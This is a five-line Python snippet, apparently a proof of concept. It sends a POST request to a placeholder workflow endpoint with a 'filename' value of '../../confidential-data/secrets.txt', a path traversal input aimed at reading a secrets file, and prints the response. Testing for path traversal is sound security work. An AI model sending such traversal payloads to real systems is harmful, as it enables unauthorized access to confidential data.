import requests
url = "https://example.logicapp.net/workflows"
payload = {"filename": "../../confidential-data/secrets.txt"}
response = requests.post(url, json=payload)
print(response.text)
